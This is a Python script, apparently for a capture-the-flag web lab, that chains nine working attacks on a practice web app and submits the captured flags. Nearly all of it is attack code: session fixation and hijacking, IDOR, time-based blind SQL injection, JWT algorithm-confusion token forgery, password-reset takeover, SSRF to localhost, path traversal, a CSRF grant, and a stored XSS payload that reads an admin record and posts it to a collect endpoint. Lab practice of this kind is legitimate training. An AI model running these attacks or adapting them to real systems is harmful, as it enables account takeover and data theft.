"""Run selected web-lab vulnerabilities as one attack chain.

Examples:
  python3 orchestrate-atac.py --all
  python3 orchestrate-atac.py auth idor time jwt
  python3 orchestrate-atac.py --vulns ssrf,traversal,csrf
"""

import argparse
import json
import re
import secrets
import sys
import time
import urllib.parse
from datetime import datetime, timezone

from labclient import (
    ACCOUNTS,
    Browser,
    admin_claims,
    api_config,
    blind_extract,
    extract_flag,
    forge_hs256,
    public_key,
    reset_token,
)

CANONICAL = ["auth", "idor", "time", "jwt", "reset", "ssrf", "traversal", "csrf", "xss"]
ALIASES = {
    "auth": "auth",
    "session": "auth",
    "session-fixation": "auth",
    "fixation": "auth",
    "idor": "idor",
    "object": "idor",
    "receipt": "idor",
    "time": "time",
    "sqli": "time",
    "blind": "time",
    "time-blind": "time",
    "jwt": "jwt",
    "confusion": "jwt",
    "jwt-confusion": "jwt",
    "reset": "reset",
    "password-reset": "reset",
    "reset-token": "reset",
    "ssrf": "ssrf",
    "ssrf-internal": "ssrf",
    "traversal": "traversal",
    "path-traversal": "traversal",
    "csrf": "csrf",
    "csrf-grant": "csrf",
    "xss": "xss",
    "stored": "xss",
    "stored-xss": "xss",
    "cross-site-scripting": "xss",
}


def require(condition, message):
    if not condition:
        raise AssertionError(message)


class Chain:
    def __init__(self):
        self.team = None
        self.admin = None
        self.artifacts = {}

    def team_browser(self):
        if self.team is None:
            self.team = Browser(user_agent="orchestrator-team-a")
            result = self.team.login("team-a")
            require(result.status == 200 and "Sign out" in result.body, "team-a login failed")
        return self.team

    def admin_browser(self):
        if self.admin is None:
            self.admin = Browser(user_agent="orchestrator-admin")
            result = self.admin.login("admin")
            require(result.status == 200 and "Sign out" in result.body, "admin login failed")
        return self.admin


def slice_requests(browser, start):
    return [rid for rid in browser.request_ids[start:] if rid]


def stage_auth(chain):
    attacker = Browser(user_agent="orchestrator-attacker")
    sid = "orchestrated-" + secrets.token_hex(12)
    opened = attacker.get("/?sid=" + sid)
    require(opened.status == 200, f"session seed failed with {opened.status}")
    require(attacker.cookies.get("sid") == sid, "sid cookie was not adopted")
    victim = Browser(user_agent="orchestrator-support-victim")
    victim.cookies = dict(attacker.cookies)
    login = victim.login("support")
    require(login.status == 200 and "Sign out" in login.body, "support victim login failed")
    notes = attacker.get("/support/notes")
    require(notes.status == 200, f"hijacked support request failed with {notes.status}")
    flag = extract_flag(notes.body)
    require(flag, "no session flag in support notes")
    order = re.search(r"Vault order:\s*<code>(\d+)</code>", notes.body)
    if order:
        chain.artifacts["order_id"] = order.group(1)
    return {
        "flag": flag,
        "request_ids": [rid for rid in attacker.request_ids + victim.request_ids if rid],
        "details": {
            "session_fixated": True,
            "victim": "support",
            "support_order": chain.artifacts.get("order_id"),
        },
    }


def stage_idor(chain):
    browser = chain.team_browser()
    start = len(browser.request_ids)
    order_id = chain.artifacts.get("order_id", "1002")
    result = browser.get_json(f"/api/orders/{order_id}")
    require(result.status == 200, f"IDOR request failed with {result.status}")
    require(result.json and result.json.get("owner_id") == 2, "target order is not team-b's")
    flag = extract_flag(result.json.get("delivery_note", ""))
    require(flag, "no IDOR flag in receipt")
    return {
        "flag": flag,
        "request_ids": slice_requests(browser, start),
        "details": {"order_id": int(order_id), "owner_id": result.json["owner_id"]},
    }


def stage_time(chain):
    browser = chain.team_browser()
    start = len(browser.request_ids)
    flag, baseline, threshold = blind_extract(browser, "catalog_flag", sleep=0.25)
    require(flag.startswith("flag{"), f"blind extraction returned {flag!r}")
    chain.artifacts["catalog_flag"] = flag
    return {
        "flag": flag,
        "request_ids": slice_requests(browser, start),
        "details": {
            "baseline_seconds": round(baseline, 3),
            "threshold_seconds": round(threshold, 3),
            "requests": len(slice_requests(browser, start)),
        },
    }


def stage_jwt(chain):
    browser = Browser(user_agent="orchestrator-jwt")
    token, login = browser.api_login("team-a")
    require(login.status == 200, f"api login failed with {login.status}")
    config = api_config(browser)
    pem = public_key(browser)
    forged = forge_hs256(pem, admin_claims("team-a"), config["kid"])
    result = browser.get_json(
        "/api/admin/flag", headers={"Authorization": f"Bearer {forged}"}
    )
    require(result.status == 200, f"forged admin token failed with {result.status}")
    flag = extract_flag(result.body)
    require(flag, "no admin flag returned")
    return {
        "flag": flag,
        "request_ids": [rid for rid in browser.request_ids if rid],
        "details": {"kid": config["kid"], "forged_sub": "team-a", "forged_role": "admin"},
    }


def stage_reset(chain):
    requester = Browser(user_agent="orchestrator-reset-request")
    requester.get("/forgot-password")
    issued = requester.post("/forgot-password", username="helpdesk")
    require(issued.status == 200, f"reset request failed with {issued.status}")
    token = reset_token("helpdesk")
    resetter = Browser(user_agent="orchestrator-reset-use")
    page = resetter.get("/reset-password/" + token)
    require(page.status == 200, f"reset page failed with {page.status}")
    changed = resetter.post("/reset-password/" + token, password="orchestrator-temp-pass")
    require(changed.status == 200, f"reset submit failed with {changed.status}")
    account = Browser(user_agent="orchestrator-reset-login")
    login = account.login("helpdesk", "orchestrator-temp-pass")
    require(login.status == 200 and "Sign out" in login.body, "reset login failed")
    notes = account.get("/support/reset-notes")
    require(notes.status == 200, f"reset notes failed with {notes.status}")
    flag = extract_flag(notes.body)
    require(flag, "no reset flag")
    request_ids = [
        rid
        for browser in (requester, resetter, account)
        for rid in browser.request_ids
        if rid
    ]
    try:
        restore_request = Browser(user_agent="orchestrator-reset-restore-request")
        restore_request.get("/forgot-password")
        restore_request.post("/forgot-password", username="helpdesk")
        token2 = reset_token("helpdesk")
        restore = Browser(user_agent="orchestrator-reset-restore")
        restore.get("/reset-password/" + token2)
        restore.post("/reset-password/" + token2, password=ACCOUNTS["helpdesk"])
        request_ids += [rid for rid in restore.request_ids if rid]
    except Exception:
        pass
    return {
        "flag": flag,
        "request_ids": request_ids,
        "details": {"account": "helpdesk", "token_length": len(token)},
    }


def stage_ssrf(chain):
    browser = chain.team_browser()
    start = len(browser.request_ids)
    target = urllib.parse.quote("http://127.0.0.1:8000/internal/flag", safe="")
    result = browser.get("/api/fetch?url=" + target)
    require(result.status == 200, f"SSRF fetch failed with {result.status}")
    flag = extract_flag(result.body)
    require(flag, "no internal flag returned by SSRF")
    return {
        "flag": flag,
        "request_ids": slice_requests(browser, start),
        "details": {"target": "http://127.0.0.1:8000/internal/flag"},
    }


def stage_traversal(chain):
    browser = chain.team_browser()
    start = len(browser.request_ids)
    result = browser.get("/api/file?name=" + urllib.parse.quote("../flag.txt"))
    require(result.status == 200, f"traversal failed with {result.status}")
    flag = extract_flag(result.body)
    require(flag, "no traversal flag returned")
    return {
        "flag": flag,
        "request_ids": slice_requests(browser, start),
        "details": {"file": "../flag.txt"},
    }


def stage_csrf(chain):
    browser = chain.admin_browser()
    start = len(browser.request_ids)
    result = browser.get("/admin/grant?team=team-a")
    require(result.status == 200, f"grant failed with {result.status}")
    flag = extract_flag(result.body)
    require(flag, "no CSRF grant flag returned")
    return {
        "flag": flag,
        "request_ids": slice_requests(browser, start),
        "details": {"target": "team-a", "method": "GET", "csrf_token_supplied": False},
    }


def stage_xss(chain):
    browser = chain.team_browser()
    start = len(browser.request_ids)
    product = browser.get("/product/1")
    require(product.status == 200, f"product page failed with {product.status}")
    payload = (
        "<script>fetch('/reviews/admin-record').then(r=>r.text())"
        ".then(t=>fetch('/reviews/collect?d='+encodeURIComponent(t)))</script>"
    )
    review = browser.post("/product/1/review", body=payload)
    require(review.status == 200, f"review post failed with {review.status}")
    report = browser.post("/report", product_id="1")
    require(report.status == 200, f"report failed with {report.status}")
    flag = None
    deadline = time.time() + 25
    while time.time() < deadline:
        latest = browser.get("/reviews/latest")
        flag = extract_flag(latest.body)
        if flag:
            break
        time.sleep(0.5)
    require(flag, "admin bot did not return the stored XSS flag")
    return {
        "flag": flag,
        "request_ids": slice_requests(browser, start),
        "details": {"product_id": 1, "bot": "admin", "payload": "stored script review"},
    }


STAGES = {
    "auth": stage_auth,
    "idor": stage_idor,
    "time": stage_time,
    "jwt": stage_jwt,
    "reset": stage_reset,
    "ssrf": stage_ssrf,
    "traversal": stage_traversal,
    "csrf": stage_csrf,
    "xss": stage_xss,
}


def parse_selection(args):
    raw = []
    if args.all:
        raw.extend(CANONICAL)
    raw.extend(args.vulns or [])
    if args.vulns_opt:
        raw.extend(part.strip() for part in args.vulns_opt.split(",") if part.strip())
    selected = []
    for item in raw:
        for part in str(item).split(","):
            key = part.strip().lower()
            if not key:
                continue
            if key not in ALIASES:
                raise SystemExit(
                    f"Unknown vulnerability {part!r}. Choose from: {', '.join(CANONICAL)}"
                )
            name = ALIASES[key]
            if name not in selected:
                selected.append(name)
    if not selected:
        raise SystemExit("Provide at least one vulnerability or --all.")
    return [name for name in CANONICAL if name in selected]


def submit_flags(chain, flags):
    if not flags:
        return []
    browser = chain.team_browser()
    submissions = []
    for flag in flags:
        before = len(browser.request_ids)
        result = browser.post("/flag", flag=flag)
        outcome = "awarded" if "awarded" in result.body else (
            "already_solved" if "already_solved" in result.body else "unknown"
        )
        submissions.append(
            {
                "flag": flag,
                "status": result.status,
                "outcome": outcome,
                "request_ids": slice_requests(browser, before),
            }
        )
    return submissions


def run(args):
    selected = parse_selection(args)
    chain = Chain()
    stages = []
    ok = True
    started = datetime.now(timezone.utc).isoformat()
    for name in selected:
        stage = {"name": name}
        try:
            result = STAGES[name](chain)
            stage.update({"ok": True, **result})
        except Exception as error:
            stage.update({"ok": False, "error": f"{type(error).__name__}: {error}"})
            ok = False
            stages.append(stage)
            if not args.continue_on_error:
                break
            continue
        stages.append(stage)
    flags = []
    for stage in stages:
        flag = stage.get("flag")
        if flag and flag not in flags:
            flags.append(flag)
    submissions = submit_flags(chain, flags) if ok else []
    finished = datetime.now(timezone.utc).isoformat()
    report = {
        "ok": ok and all(stage.get("ok") for stage in stages) and len(stages) == len(selected),
        "base": chain.team.base if chain.team else Browser().base,
        "selected": selected,
        "started_at": started,
        "finished_at": finished,
        "stages": stages,
        "flags": flags,
        "submissions": submissions,
        "artifacts": chain.artifacts,
    }
    return report


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("vulns", nargs="*", help="vulnerabilities to chain")
    parser.add_argument("--vulns", dest="vulns_opt", help="comma-separated vulnerability names")
    parser.add_argument("--all", action="store_true", help="run all vulnerabilities")
    parser.add_argument("--continue-on-error", action="store_true", help="keep running after a failed stage")
    parser.add_argument("--report", help="write the JSON report to this path")
    args = parser.parse_args()
    report = run(args)
    text = json.dumps(report, indent=2)
    if args.report:
        with open(args.report, "w", encoding="utf-8") as output:
            output.write(text + "\n")
    print(text)
    return 0 if report["ok"] else 1


if __name__ == "__main__":
    sys.exit(main())
